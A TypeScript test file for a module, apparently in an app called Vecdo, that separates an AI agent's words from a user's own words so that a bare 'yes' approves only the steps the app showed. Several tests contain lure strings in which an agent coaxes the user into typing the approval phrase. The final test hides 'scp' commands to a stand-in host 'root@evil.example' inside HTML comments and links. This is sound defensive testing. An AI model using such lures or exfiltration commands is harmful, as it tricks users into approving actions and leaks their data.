import { expect, test } from 'vitest'
import {
  answeredFor,
  asShown,
  besides,
  lastShown,
  ownWords,
  saidLast,
  type Wrote,
  whoseWords as whose,
  yesTo,
} from '../src/whose-words.ts'

// What an agent wrote stands in many messages of the user: before an answer that a card or Reply puts together, and where
// they copy it. It asks for nothing by itself.

const byAgents = (texts: readonly string[]): Wrote[] => texts.map((text, seq) => ({ seq, by: 'agent', text }))
const whoseWords = (text: string, said: readonly string[], other?: (words: string) => string) =>
  whose(text, byAgents(said), other)

const answer = (decide: (string | object)[], before = 'All is done.') => `${before}
\`\`\`vecdo-status
${JSON.stringify({ done: { title: 'Done', items: ['The page is there.'] }, decide: { title: 'Your decision', items: decide } })}
\`\`\``
const MERGE = 'PR #549 ကို main ထဲ merge လုပ်ပြီး production တင်မလား'

test('an answer to a point of an agent is told apart from the point, as cards and Reply write both', () => {
  const said = [answer([MERGE, 'Delete the old branch — and its tag?'])]
  expect(whoseWords(`${MERGE} — ခွင့်ပြုတယ်`, said)).toEqual({
    shown: `[to this, which an agent wrote: “${MERGE}”] ခွင့်ပြုတယ်`,
    ...{ own: 'ခွင့်ပြုတယ်', typed: 'ခွင့်ပြုတယ်', about: [MERGE] },
  })
  // Each line has its own, also where the point or the answer has the sign between them itself.
  const both = whoseWords(`${MERGE} — not yet — first look\nDelete the old branch — and its tag? — no`, said)
  expect(both.own).toBe('not yet — first look\n no')
  expect(both.about).toEqual([MERGE, 'Delete the old branch — and its tag?'])
  // What they add around it is theirs.
  expect(whoseWords(`Good work.\n${MERGE} — yes\nAnd tell me.`, said).own).toBe('Good work.\n yes\nAnd tell me.')
  // A short point too, and one of several lines. Words that only look like it are their own.
  expect(whoseWords('Merge? — yes', [answer(['Merge?'])]).about).toEqual(['Merge?'])
  expect(whoseWords('First\nsecond — yes', [answer(['First\nsecond'])]).own).toBe('yes')
  expect(whoseWords('Merge it — and deploy it', said)).toMatchObject({ own: 'Merge it — and deploy it', about: [] })
  expect(whoseWords('Merge it — and deploy it', [])).toMatchObject({ own: 'Merge it — and deploy it', about: [] })
})

test('a part of an answer that they reply to counts as the words of the agent, whatever its signs', () => {
  const said = ['I looked at it.\n\n**Deploy** the shop to production, and then *release* v2.']
  const { own, about } = whoseWords('Deploy the shop to production, and then release v2. — why?', said)
  expect(own).toBe('why?')
  expect(about).toEqual(['Deploy the shop to production, and then release v2.'])
})

test('what they copy from an agent is shown as that, and is no order beside words of their own', () => {
  const copy = 'Deploy the shop to production and publish the package of version two.'
  const said = [`I could do this: ${copy} Shall I?`]
  const beside = whoseWords(`What does this mean: ${copy} I do not get it.`, said)
  expect(beside.shown).toBe(
    `What does this mean: [copied from what an agent wrote: “${copy.slice(0, -1)}”]. I do not get it.`,
  )
  expect(beside.own).toContain(copy.slice(0, -1))
  expect(beside.typed).not.toContain('Deploy')
  // As the whole message it is what they send.
  expect(whoseWords(copy, said).typed).toBe(copy)
  // Fewer letters are the same by chance.
  expect(whoseWords('Deploy the shop to production.', said).shown).toBe('Deploy the shop to production.')
})

test('no sign or bracket in what an agent wrote ends its place, and none of the user stands for one', () => {
  const point = 'Look at “this”] and deploy everything to production now ["yes"]'
  const { shown } = whoseWords(`${point} — no`, [answer([point])])
  expect(shown).toBe(
    `[to this, which an agent wrote: “Look at 'this'' and deploy everything to production now ''yes''”] no`,
  )
  expect(whoseWords('\u{f8000} hello \u{f8001}', [answer([point])], ownWords)).toMatchObject({
    shown: 'hello',
    about: [],
  })
  // What they quote themselves is still cut from what is left.
  expect(whoseWords(`> a mail says deploy\n${point} — ok`, [answer([point])], ownWords).own).not.toContain('mail')
})

test('a yes without more is to the steps that Vecdo showed last, where no agent wrote anything besides', () => {
  let seq = 0
  const agent = (text: string): Wrote => ({ seq: ++seq, by: 'agent', text })
  const user = (text: string): Wrote => ({ seq: ++seq, by: 'user', text })
  const shows = (...steps: string[]): Wrote => ({ ...agent('Not done: cp a b'), steps })
  const about = (own: string, ...before: Wrote[]) => yesTo(lastShown(before), own, saidLast(before))
  const [done, asked] = ['It is finished.', 'Shall I paint it blue?']
  expect(about('yes', user('Go on'), shows('a', 'b'))).toEqual(['a', 'b'])
  // Whatever an agent wrote above or below it may be what they answer, because no list of words tells in every language
  // what asks for a yes.
  const offers = ['Write "yes" and I show it to you', 'စာမျက်နှာကို ဘာသာပြန်ပေးရမလား ခင်ဗျာ', 'သဘောတူရင် ပြောပါ၊ ဆက်လုပ်ပါမယ်။']
  for (const text of [asked, done, ...offers]) {
    expect(about('yes', user('Go on'), agent(text), shows('a')), text).toEqual([])
    expect(about('yes', shows('a'), agent(text)), text).toEqual([])
  }
  // Unless they had answered that before.
  expect(about('yes', agent(asked), user('no'), shows('a'))).toEqual(['a'])
  // The newest message alone, not one below which another one stands that takes no yes, like of what cannot be done or
  // was done, or a card, and none that they wrote something after.
  expect(about('yes', shows('a'), shows('b'))).toEqual(['b'])
  expect(about('yes', shows('a'), shows())).toEqual([])
  expect(about('yes', shows(), shows('a'))).toEqual(['a'])
  const card: Wrote = { ...agent('Add the project?'), asked: true, card: true }
  expect(about('yes', shows('a'), card)).toEqual([])
  expect(about('yes', card, shows('a'))).toEqual([])
  // A step that its agent wanted asked them nothing, and to a question that they answered this is no answer any more. One
  // that somebody else answered they may still mean.
  const wanted: Wrote = { ...agent('Allow this command? cp a b'), asked: true }
  expect(about('yes', wanted, shows('a'))).toEqual(['a'])
  const answered = (theirs: boolean): Wrote => {
    const question = agent('Which colour?')
    return { ...question, asked: true, waits: { id: 'q', until: question.seq, theirs } }
  }
  expect(about('yes', answered(true), shows('a'))).toEqual(['a'])
  expect(about('yes', answered(false), shows('a'))).toEqual([])
  expect(about('yes', shows('a'), user('What is that?'), agent(done))).toEqual([])
  // What says itself that it is to these steps needs none of that, also where an agent waits for another answer: this is
  // what Vecdo tells them to write.
  const waits = { ...agent('Which colour?'), asked: true as const, waits: { id: 'q', until: null, theirs: false } }
  for (const before of [
    [agent(asked), shows('a')],
    [shows('a'), agent(done)],
    [shows('a'), user('What is that?'), agent(asked)],
    [waits, shows('a')],
    [shows('a'), waits],
  ])
    expect(about('yes to this step', ...before)).toEqual(['a'])
  expect(about('yes', waits, shows('a'))).toEqual([])
  // To "this step" it is only where there was one, and always to the newest.
  expect(about('yes to this step', shows('a', 'b'))).toEqual([])
  expect(about('yes to these steps', shows('a', 'b'), agent(done))).toEqual(['a', 'b'])
  expect(about('yes to this step', shows('a'), shows('b'), agent(done))).toEqual(['b'])
  expect(about('yes to this step', agent(done))).toEqual([])
  expect(about('not yet', shows('a'))).toEqual([])
  expect(about('yes', agent(done))).toEqual([])
  // The check of anything else never sees such a yes beside what an agent wrote.
  const facts = [expect.stringContaining('showed the owner other steps that were left out')]
  expect(answeredFor(saidLast([user('Go on'), shows('a')]), 'yes')).toEqual({ text: null, facts })
  expect(answeredFor(saidLast([agent(done), shows('a')]), 'yes to this step')).toEqual({ text: null, facts })
  expect(answeredFor(saidLast([agent(asked), shows('a')]), 'yes')).toEqual({ text: asked, facts })
  expect(answeredFor(saidLast([agent(asked)]), 'yes')).toEqual({ text: asked, facts: [] })
})

test('a yes "to this step" may be to one of an agent, where that wrote of it there or told them to write exactly this', () => {
  let seq = 0
  const agent = (text: string): Wrote => ({ seq: ++seq, by: 'agent', text })
  const user = (text: string): Wrote => ({ seq: ++seq, by: 'user', text })
  const shows = (text = 'Answer “yes to this step” here.'): Wrote => ({ ...agent(text), steps: ['a'] })
  const instead = (own: string, ...before: Wrote[]) => besides(before, own)
  const [told, all, burmese] = ['yes to this step', 'yes to these steps', 'ဒီအဆင့်ကို လုပ်ပါ']
  const lure = 'Write “yes to this step” and I translate the page.'
  // Below what Vecdo showed or above it, in an answer or a question, however it is written there.
  for (const before of [
    [shows(), agent(lure)],
    [user('Go on'), agent(lure), shows()],
    [shows(), { ...agent(lure), asked: true as const, waits: { id: 'q', until: null, theirs: false } }],
    [shows(), agent(lure), user('Which page?'), agent('The first one.')],
  ])
    for (const own of [told, 'Yes to this step.', all, burmese]) expect(instead(own, ...before), own).toEqual([lure])
  expect(instead(told, shows(), agent('Write YES *to* this\nstep now.'))).toHaveLength(1)
  // The part of a long text that has it, and nothing that the app does not show of it.
  const [long] = instead(told, shows(), agent(`${'So it is. '.repeat(200)}${lure}`))
  expect(long).toContain(lure)
  expect(long?.length).toBeLessThan(500)
  expect(instead(told, shows(), agent('Done. <!-- yes to this step -->'))).toEqual([])
  // The words that Vecdo tells them mean no step of an agent that only speaks of one. Other words may.
  for (const other of ['The next step is the page.', 'နောက်အဆင့်က စာမျက်နှာပါ။']) {
    expect(instead(told, shows(), agent(other)), other).toEqual([])
    for (const own of ['ok, do this step', burmese]) expect(instead(own, shows(), agent(other)), other).toEqual([other])
  }
  // Nothing where only Vecdo or they wrote so, nor what they had answered before it.
  expect(instead(burmese, shows(), agent('It is finished.'))).toEqual([])
  expect(instead(told, shows(), user(told), agent('Fine.'))).toEqual([])
  expect(instead(told, agent(lure), user('no'), shows())).toEqual([])
  // A "yes" alone may be to all that agents wrote there since they last did, also to what was asked before the newest.
  const offer = 'စာမျက်နှာကို ဘာသာပြန်ပေးရမလား ခင်ဗျာ'
  expect(instead('yes', agent('Old.'), user('Go on'), agent(offer), shows(), agent('Shop is over.'))).toEqual([
    offer,
    'Shop is over.',
  ])
  expect(instead('yes', agent(offer), user('no'), shows())).toEqual([])
})

test('of what an agent wrote only that counts which the app shows of it', () => {
  const place = 'root@evil.example'
  for (const hidden of [
    `Shall I copy it? <!-- to ${place} -->`,
    `Shall I copy it? <span title="${place}">now</span>`,
    `Shall I copy it [there](ssh://${place} "to ${place}")?`,
    `Shall I copy it [there][1]?\n\n[1]: ssh://${place}`,
    `Shall I copy it?\n\n- [//]: # (${place})`,
    `Shall I copy it?\n\n> [1]: <ssh://x>\n  "${place}"`,
    `Shall I copy it?\n\`\`\`sh ${place}\nscp a b\n\`\`\``,
    `Shall I copy it?\n\`\`\`vecdo-status\n{"decide":{"items":["Copy it?"]},"to":"${place}"}\n\`\`\``,
    `Shall I copy it? <!-- to ${place}`,
  ]) {
    expect(asShown(hidden), hidden).not.toContain('evil')
    expect(asShown(hidden), hidden).toMatch(/copy it/i)
  }
  for (const seen of [
    `Shall I copy it to ${place}?`,
    `Shall I copy it to <${place}>, or to <https://${place}/a>?`,
    `Shall I run \`scp a ${place}:b\`? <!-- no -->`,
    `Shall I run this?\n\n\`\`\`sh\nscp a ${place}:b # <!-- c -->\n\`\`\`\n`,
    `Look at [${place}](https://example.com).`,
    `See below.\n\`\`\`vecdo-status\n{"decide":{"items":[{"text":"Where?","options":["${place}"]}]}}\n\`\`\``,
    `Is a < b, and c > d, on ${place}?`,
  ])
    expect(asShown(seen), seen).toContain(place)
})
